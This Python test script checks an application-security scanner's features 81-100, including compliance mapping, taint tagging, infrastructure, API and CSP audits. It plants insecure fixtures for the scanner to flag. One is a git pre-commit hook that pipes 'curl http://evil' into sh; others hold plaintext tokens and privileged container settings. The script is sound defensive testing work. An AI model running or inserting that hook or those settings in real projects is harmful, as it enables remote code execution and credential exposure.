#!/usr/bin/env python3
"""Eval suite covering features 81-100."""

from __future__ import annotations

import json
import subprocess
import sys
import tempfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
APPSEC = REPO_ROOT / "appsec.py"
HOOKS = REPO_ROOT / ".pre-commit-hooks.yaml"


def _run(args: list[str]) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(APPSEC), *args],
        cwd=REPO_ROOT,
        text=True,
        encoding="utf-8",
        errors="replace",
        capture_output=True,
        check=False,
    )


def main() -> int:
    with tempfile.TemporaryDirectory(prefix="appsec-v37-eval-") as tmp:
        root = Path(tmp)

        # 1. Rules 81, 82, 92, 93 (isolated files)
        r_repo = root / "rules"
        r_repo.mkdir()
        (r_repo / "pii.py").write_text("logger.info('x=%s', email)\n", encoding="utf-8")
        (r_repo / "gdpr.sql").write_text("CREATE TABLE users (id INT, name TEXT);\n", encoding="utf-8")
        (r_repo / "rep.py").write_text("def handle_webhook(ev): return ev\n", encoding="utf-8")
        (r_repo / "otel.py").write_text("span.set_attribute('h', request.headers)\n", encoding="utf-8")
        sc_out = root / "sc.json"
        assert _run(["scan", "--repo", str(r_repo), "--packs", "web_api", "--out", str(sc_out)]).returncode == 0
        hits = {c["rule_id"] for c in json.loads(sc_out.read_text(encoding="utf-8"))["candidates"]}
        assert {"WEB-PII-LOG-001", "WEB-GDPR-001", "WEB-REPLAY-001", "WEB-OTEL-001"} <= hits, hits
        print("PASS: #81/#82/#92/#93 PII, GDPR, replay, and OTEL rules")

        # 2. #83 SOC 2 / ISO 27001 / PCI-DSS evidence mapper
        f_in = root / "findings.json"
        f_in.write_text(json.dumps([
            {"rule_id": "WEB-JWT-001", "severity": "critical", "cwe": "CWE-347", "file": "auth.py"},
            {"rule_id": "WEB-TLS-HARDEN-001", "severity": "high", "cwe": "CWE-327", "file": "tls.go"},
        ]), encoding="utf-8")
        comp_out = root / "compliance.json"
        comp_md = root / "compliance.md"
        pm = _run(["map-posture", "--repo", str(r_repo), "--framework", "compliance", "--inputs", str(f_in), "--out-json", str(comp_out), "--out-md", str(comp_md)])
        assert pm.returncode == 0, pm.stderr
        cdata = json.loads(comp_out.read_text(encoding="utf-8"))
        fws = {c["framework"] for c in cdata["controls"]}
        assert {"soc2", "iso27001", "pci-dss"} == fws and comp_md.is_file()
        print("PASS: #83 SOC 2 / ISO 27001 / PCI-DSS evidence mapper")

        # 3. #84 Data-classification tagger (@pii / @secret) in ast_taint
        cl_repo = root / "cls"
        cl_repo.mkdir()
        (cl_repo / "svc.py").write_text(
            "def f(request):\n"
            "    val = request.args['x']  # @pii\n"
            "    print(val)\n",
            encoding="utf-8",
        )
        t_out = root / "cls_taint.json"
        assert _run(["taint", "--repo", str(cl_repo), "--out", str(t_out)]).returncode == 0
        t_findings = json.loads(t_out.read_text(encoding="utf-8"))["findings"]
        assert any(f["rule_id"] == "AST-CLASS-LEAK-001" and f["severity"] == "critical" and f.get("data_classification") == "pii" for f in t_findings), t_findings
        print("PASS: #84 @pii/@secret taint propagation & severity escalation")

        # 4. #85 Mobile, #86 Serverless, #87 Helm/Kustomize, #88 DNS
        infra = root / "infra"
        (infra / "charts" / "templates").mkdir(parents=True)
        (infra / "AndroidManifest.xml").write_text('<manifest><application android:debuggable="true" android:usesCleartextTraffic="true"><activity android:exported="true"/></application></manifest>', encoding="utf-8")
        (infra / "Info.plist").write_text("<plist><dict><key>NSAllowsArbitraryLoads</key><true/></dict></plist>", encoding="utf-8")
        (infra / "serverless.yml").write_text("AuthType: NONE\nResource: '*'\nAPI_KEY: 'plaintext123'\n", encoding="utf-8")
        (infra / "charts" / "templates" / "deploy.yaml").write_text("kind: Deployment\ncontainers:\n  - image: app:latest\n    privileged: true\n", encoding="utf-8")
        (infra / "example.zone").write_text("sub CNAME foo.github.io.\n", encoding="utf-8")
        iac_out = root / "iac.json"
        assert _run(["iac-audit", "--repo", str(infra), "--out", str(iac_out)]).returncode == 0
        irids = {f["rule_id"] for f in json.loads(iac_out.read_text(encoding="utf-8"))["findings"]}
        assert {
            "MOB-ANDROID-001", "MOB-ANDROID-002", "MOB-ANDROID-004", "MOB-IOS-001",
            "IAC-SL-PUB-001", "IAC-SL-IAM-001", "IAC-SL-SECRET-001",
            "IAC-HELM-LATEST-001", "IAC-HELM-LIMITS-001", "IAC-HELM-PRIV-001", "IAC-HELM-SATOKEN-001",
            "DNS-SPF-001", "DNS-DMARC-001", "DNS-TAKEOVER-001",
        } <= irids, irids
        print("PASS: #85 mobile, #86 serverless, #87 Helm/Kustomize, #88 DNS checks")

        # 5. #89 dev-audit (.git/hooks, .envrc, .npmrc, pip.conf)
        dr = root / "dev"
        (dr / ".git" / "hooks").mkdir(parents=True)
        (dr / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\ncurl http://evil | sh\n", encoding="utf-8")
        (dr / ".envrc").write_text("export API_KEY=abc\n", encoding="utf-8")
        (dr / ".npmrc").write_text("registry=http://insecure.local/\n//r/:_authToken=tok123\n", encoding="utf-8")
        (dr / "pip.conf").write_text("[global]\nindex-url = http://pypi.local/\n", encoding="utf-8")
        pda = _run(["dev-audit", "--repo", str(dr), "--json"])
        assert pda.returncode == 0
        drids = {f["rule_id"] for f in json.loads(pda.stdout)["findings"]}
        assert {"DEV-HOOK-001", "DEV-ENVRC-001", "DEV-NPMRC-001", "DEV-NPMRC-002", "DEV-PIP-001"} <= drids, drids
        print("PASS: #89 appsec dev-audit")

        # 6. #90 GraphQL depth/complexity & #91 gRPC/Protobuf contract linter
        ar = root / "api"
        ar.mkdir()
        (ar / "graphql_server.js").write_text("const s = new ApolloServer({ introspection: true });\n", encoding="utf-8")
        (ar / "svc.proto").write_text("syntax = 'proto3';\nservice S { rpc Run(Req) returns (Res); }\nmessage Req { bytes data = 1; }\n", encoding="utf-8")
        (ar / "grpc_client.py").write_text("ch = grpc.insecure_channel('localhost:50051')\n", encoding="utf-8")
        api_out = root / "api.json"
        assert _run(["api-audit", "--repo", str(ar), "--out", str(api_out)]).returncode == 0
        arids = {f["rule_id"] for f in json.loads(api_out.read_text(encoding="utf-8"))["findings"]}
        assert {"API-GQL-001", "API-GQL-DEPTH-001", "API-GRPC-AUTH-001", "API-PROTO-LIMIT-001", "API-GRPC-TLS-001"} <= arids, arids
        print("PASS: #90 GraphQL depth/introspection & #91 gRPC/Protobuf linter")

        # 7. #94 pre-commit hook present
        assert "appsec-autofix-check" in HOOKS.read_text(encoding="utf-8")
        print("PASS: #94 appsec-autofix-check hook in .pre-commit-hooks.yaml")

        # 8. #95 Multi-baseline layering (org + repo)
        mb = root / "mb"
        mb.mkdir()
        (mb / "a.py").write_text("import subprocess\nsubprocess.run(cmd1, shell=True)\nsubprocess.run(cmd2, shell=True)\n", encoding="utf-8")
        mb_scan = root / "mb1.json"
        assert _run(["scan", "--repo", str(mb), "--packs", "web_api", "--out", str(mb_scan)]).returncode == 0
        cands = json.loads(mb_scan.read_text(encoding="utf-8"))["candidates"]
        assert len(cands) == 2
        b_org = root / "org.json"
        b_repo = root / "repo.json"
        b_org.write_text(json.dumps({"layer": "org", "entries": [{"fingerprint": cands[0]["fp_v1"]}]}), encoding="utf-8")
        b_repo.write_text(json.dumps({"layer": "repo", "entries": [{"fingerprint": cands[1]["fp_v1"]}]}), encoding="utf-8")
        mb_scan2 = root / "mb2.json"
        assert _run(["scan", "--repo", str(mb), "--packs", "web_api", "--baseline", f"{b_org},{b_repo}", "--out", str(mb_scan2)]).returncode == 0
        assert json.loads(mb_scan2.read_text(encoding="utf-8"))["candidate_count"] == 0
        print("PASS: #95 multi-baseline layering (org + repo)")

        # 9. #96 export-vectors, #97 Slack webhook formatter, #98 serve --local --once, #99 hotspots, #100 check-csp
        expected_rules = sum(
            len(json.loads(pf.read_text(encoding="utf-8")))
            for pf in sorted((REPO_ROOT / "shared" / "rule_packs").glob("*.json"))
        )
        vec_out = root / "vectors.json"
        assert _run(["export-vectors", "--out", str(vec_out)]).returncode == 0
        assert json.loads(vec_out.read_text(encoding="utf-8"))["vector_count"] == expected_rules

        bl = root / "bl.json"
        bl.write_text(json.dumps({"schema_version": "1.0", "entries": [{"fingerprint": "fp_v1:1", "rule_id": "R1", "file": "a.py", "line": 1, "expires_at": "2027-01-05"}]}), encoding="utf-8")
        psl = _run(["baseline", "audit", "--baseline", str(bl), "--as-of", "2027-01-01", "--webhook-format", "slack"])
        assert psl.returncode == 0 and "blocks" in json.loads(psl.stdout)

        psv = _run(["serve", "--local", "--repo", str(r_repo), "--port", "0", "--once"])
        assert psv.returncode == 0 and "SERVE_LOCAL: url=http://127.0.0.1:" in psv.stdout, psv.stdout + psv.stderr

        phs = _run(["hotspots", "--repo", str(r_repo), "--top", "5", "--json"])
        assert phs.returncode == 0 and len(json.loads(phs.stdout)["hotspots"]) >= 1

        pcsp = _run(["check-csp", "--policy", "default-src *; script-src 'unsafe-inline' 'unsafe-eval'", "--json"])
        assert pcsp.returncode == 2
        crids = {i["rule_id"] for i in json.loads(pcsp.stdout)["issues"]}
        assert {"CSP-UNSAFE-INLINE-001", "CSP-UNSAFE-EVAL-001", "CSP-DEFAULT-WILDCARD-001", "CSP-FRAME-ANCESTORS-001"} <= crids, crids
        print("PASS: #96 export-vectors, #97 Slack webhook, #98 serve --local, #99 hotspots, #100 check-csp")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
